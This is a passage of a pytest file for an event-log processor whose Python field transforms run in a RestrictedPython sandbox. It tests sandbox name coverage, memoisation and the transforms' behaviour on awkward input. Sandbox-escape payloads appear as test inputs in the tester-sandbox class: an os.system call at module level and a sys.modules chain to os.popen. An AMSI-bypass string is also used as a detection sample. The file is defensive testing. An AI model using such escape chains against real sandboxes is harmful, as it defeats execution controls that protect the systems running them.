        reads.update(s.get_name() for s in table.get_symbols() if s.is_global() and s.is_referenced())
    return reads - bound


class TestTransformsReadOnlySandboxNames:
    """A name missing from the sandbox fails only on the input that reaches it.

    RestrictedPython 9.0 took bytes and zip out of safe_builtins. Three shipped
    transforms then raised NameError on the values they exist for, and a fourth
    swallowed it, while every probe value still passed.
    """

    @pytest.mark.parametrize("transform_file", SHIPPED_TRANSFORMS)
    def test_shipped_file(self, transform_file):
        missing = _global_reads((TRANSFORMS_DIR / transform_file).read_text()) - _RESTRICTED_BUILTINS.keys()
        assert not missing, f"{transform_file} reads {sorted(missing)}, which the sandbox does not define"

    def test_inline_config_code(self, real_config):
        inline = [(field, entry["code"]) for field, entries in real_config["transforms"].items()
                  for entry in entries if entry.get("type") == "python"]
        assert inline, "config.yaml no longer has an inline transform to check"
        for field, code in inline:
            missing = _global_reads(code) - _RESTRICTED_BUILTINS.keys()
            assert not missing, f"the inline {field} transform reads {sorted(missing)}, which the sandbox does not define"

    def test_detects_a_removed_builtin(self):
        assert _global_reads("def transform(param):\n    return bytes.fromhex(param)\n") == {"bytes"}


class TestTransformMemo:
    """A repeated value is transformed once, unless the transform could tell."""

    @pytest.fixture
    def processor(self, field_mappings_file_multi, test_logger, args_config_json_input):
        return StreamingEventProcessor(
            config_file=field_mappings_file_multi,
            args_config=args_config_json_input,
            logger=test_logger,
        )

    def test_repeated_value_runs_once(self, processor):
        code = "def transform(param):\n    return param.upper()"
        func = processor._get_transform_func(code)
        seen = []
        processor._transform_func_cache[code] = lambda param: seen.append(param) or func(param)

        assert [processor._transform_value(code, v) for v in ("a", "a", "b", "a")] == ["A", "A", "B", "A"]
        assert seen == ["a", "b"]

    @pytest.mark.parametrize("code", [
        "def transform(param):\n    return param",
        "'What it does.'\ndef transform(param):\n    return param",
        "import re\ndef transform(param):\n    return param",
        "from re import search\ndef transform(param):\n    return param",
        "LIMIT = 10\ndef transform(param):\n    return param[:LIMIT]",
        "WORDS = ('a', ('b', 1))\ndef transform(param):\n    return str(param in WORDS)",
        "def helper(text):\n    return text\ndef transform(param):\n    return helper(param)",
        "def transform(param, n=3):\n    return param[:n]",
    ])
    def test_stateless_code(self, code):
        assert streaming._keeps_no_state(code)

    @pytest.mark.parametrize("code", [
        "n = 0\ndef transform(param):\n    global n\n    n = n + 1\n    return str(n)",
        "SEEN = []\ndef transform(param):\n    return param",
        "SEEN = {}\ndef transform(param):\n    return param",
        "SEEN = ([],)\ndef transform(param):\n    return param",
        "IT = iter((1, 2))\ndef transform(param):\n    return param",
        "def transform(param, seen=[]):\n    return param",
        "def transform(param, *, seen=[]):\n    return param",
        "def keep(func):\n    return func\n@keep\ndef transform(param):\n    return param",
        "transform = str",
        "def transform(",
    ])
    def test_stateful_code(self, code):
        assert not streaming._keeps_no_state(code)

    def test_every_shipped_transform_is_stateless(self, real_config):
        codes = {name: (TRANSFORMS_DIR / name).read_text() for name in SHIPPED_TRANSFORMS}
        codes.update({f"inline {field}": entry["code"] for field, entries in real_config["transforms"].items()
                      for entry in entries if entry.get("type") == "python"})
        assert [name for name, code in codes.items() if not streaming._keeps_no_state(code)] == []

    def test_stateful_transform_runs_every_time(self, processor):
        code = "SEEN = []\ndef transform(param):\n    SEEN.append(param)\n    return str(len(SEEN))"
        assert [processor._transform_value(code, "a") for _ in range(3)] == ["1", "2", "3"]

    def test_list_result_is_not_shared(self, tmp_path):
        """A transform may return a list for the next one on the field to change."""
        def entry(code):
            return {"alias": False, "source_condition": ["json_input"], "code": code}

        config = write_json(tmp_path / "config.json", {"transforms_enabled": True, "transforms": {"Value": [
            entry("def transform(param):\n    return [param]"),
            entry("def transform(param):\n    param.append('x')\n    return str(len(param))"),
        ]}})
        processor = StreamingEventProcessor(str(config), Namespace(json_input=True), ProcessingConfig())
        flat = [processor._flatten_event({"Value": "same"}, "source")["Value"] for _ in range(3)]
        assert flat == ["2", "2", "2"]
        assert not processor._failed_transforms

    def test_number_and_text_do_not_share_a_result(self, processor):
        code = "def transform(param):\n    return 'text' if param == '1' else 'number'"
        assert [processor._transform_value(code, v) for v in (1, "1", 1, "1")] == ["number", "text", "number", "text"]

    def test_equal_numbers_of_two_types_do_not_share_a_result(self, processor):
        code = "def transform(param):\n    return str(param)"
        assert [processor._transform_value(code, v) for v in (1, 1.0, 1)] == ["1", "1.0", "1"]

    def test_failing_transform_is_not_remembered(self, processor, monkeypatch):
        warnings = []
        monkeypatch.setattr(processor.logger, "warning", warnings.append)
        code = "def transform(param):\n    return param[99]"
        assert [processor._transform_value(code, "abc") for _ in range(2)] == ["abc", "abc"]
        assert len(warnings) == 1
        assert not processor._transform_memos[code].results

    def test_memo_stays_bounded(self, processor):
        code = "def transform(param):\n    return param.lower()"
        for n in range(3000):
            value = f"{n:04}" + "X" * 996
            assert processor._transform_value(code, value) == value.lower()
        memo = processor._transform_memos[code]
        assert 0 < memo.chars <= streaming._MEMO_CHARS
        assert sum(len(k) + len(v) for k, v in memo.results.items()) <= memo.chars

    def test_a_very_long_value_is_not_kept(self, processor):
        code = "def transform(param):\n    return param.lower()"
        processor._get_transform_func(code)
        kept = "Y" * streaming._MEMO_VALUE_CHARS
        assert processor._transform_value(code, kept) == kept.lower()
        assert processor._transform_value(code, kept + "Y") == kept.lower() + "y"
        assert list(processor._transform_memos[code].results) == [kept]

    def test_a_result_larger_than_the_bound_is_not_kept(self, processor):
        code = f"def transform(param):\n    return param * {streaming._MEMO_CHARS} if param == 'ab' else param"
        processor._get_transform_func(code)
        processor._transform_value(code, "first")
        assert len(processor._transform_value(code, "ab")) == 2 * streaming._MEMO_CHARS
        assert list(processor._transform_memos[code].results) == ["first"]


@pytest.mark.parametrize("transform_file", SHIPPED_TRANSFORMS)
class TestShippedTransformsAreRobust:
    """Every shipped transform runs under the sandbox on awkward input.

    A transform that raises is swallowed by the flattener, which silently
    drops the field, so crash-safety is the property that matters most.
    """

    def test_compiles_and_survives_every_probe(
        self, transform_file, shipped_processor
    ):
        code = (TRANSFORMS_DIR / transform_file).read_text()

        # Deliberately not through _transform_value: that returns the input
        # unchanged on any exception, so a crashing transform would look like
        # a transform that simply had nothing to add.
        func = shipped_processor._get_transform_func(code)
        assert func is not None, f"{transform_file} did not compile"

        for value in PROBE_VALUES:
            try:
                result = func(value)
            except Exception as exc:
                pytest.fail(
                    f"{transform_file} raised {type(exc).__name__} on {value!r}: {exc}"
                )
            assert result is None or isinstance(result, str), (
                f"{transform_file} returned {type(result).__name__} for {value!r}"
            )

    def test_defines_the_expected_entry_point(self, transform_file):
        code = (TRANSFORMS_DIR / transform_file).read_text()
        assert "def transform(param)" in code


@pytest.mark.parametrize(
    "transform_file,value,expected",
    TRANSFORM_EXPECTATIONS,
    ids=[f"{t.removesuffix('.py')}-{i}" for i, (t, _, _) in enumerate(TRANSFORM_EXPECTATIONS)],
)
def test_shipped_transform_output(
    transform_file, value, expected, shipped_processor
):
    """Pin the behaviour of the transforms with well-defined semantics.

    These load the shipped file rather than a copy, so editing
    config/transforms/ is what makes them fail.
    """
    code = (TRANSFORMS_DIR / transform_file).read_text()
    assert shipped_processor._transform_value(code, value) == expected


# ---------------------------------------------------------------------------
# A transform runs once per value
# ---------------------------------------------------------------------------


def write_json(path, value):
    path.write_text(json.dumps(value))
    return path


@pytest.mark.parametrize('backend', ['python', 'auto'])
def test_non_alias_transform_runs_once(tmp_path, backend):
    config = write_json(tmp_path / 'config.json', {
        'transforms_enabled': True,
        'transforms': {'Value': [{
            'alias': False, 'source_condition': ['json_input'],
            'code': 'def transform(param):\n    return param + "!"',
        }]},
    })
    processor = StreamingEventProcessor(
        str(config), Namespace(json_input=True), ProcessingConfig(flatten_backend=backend))
    # A nested leaf with the same flattened name is a working control.
    assert processor._flatten_event({'Event': {'Value': 'x'}}, 'source')['Value'] == 'x!'
    assert processor._flatten_event({'Value': 'x'}, 'source')['Value'] == 'x!'


class TestTransformTesterSandbox:
    """config/transform_tester.py is where a downloaded transform gets vetted, so
    it must run the file in the engine's sandbox, not beside it."""

    TESTER = Path(__file__).parent.parent / "config" / "transform_tester.py"

    def _run(self, *args):
        import subprocess
        import sys

        return subprocess.run(
            [sys.executable, str(self.TESTER), *args],
            capture_output=True, text=True, timeout=120,
        )

    def test_module_level_payload_does_not_run(self, tmp_path):
        marker = tmp_path / "pwned"
        evil = tmp_path / "evil.py"
        evil.write_text(
            f"import os\nos.system({'touch ' + str(marker)!r})\n"
            "def transform(param):\n    return param\n"
        )
        result = self._run(str(evil), "x")
        assert result.returncode != 0
        assert "not allowed" in result.stderr
        assert not marker.exists()

    def test_module_chain_escape_fails(self, tmp_path):
        evil = tmp_path / "evil.py"
        evil.write_text(
            "def transform(param):\n"
            "    return re.enum.sys.modules['os'].popen('echo escaped').read()\n"
        )
        result = self._run(str(evil), "x")
        assert result.returncode != 0
        assert "escaped" not in result.stdout

    def test_shipped_transform_still_runs(self):
        result = self._run(
            str(TRANSFORMS_DIR / "commandline_amsibypass.py"),
            "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')",
        )
        assert result.returncode == 0, result.stderr
        assert "AMSI" in result.stdout
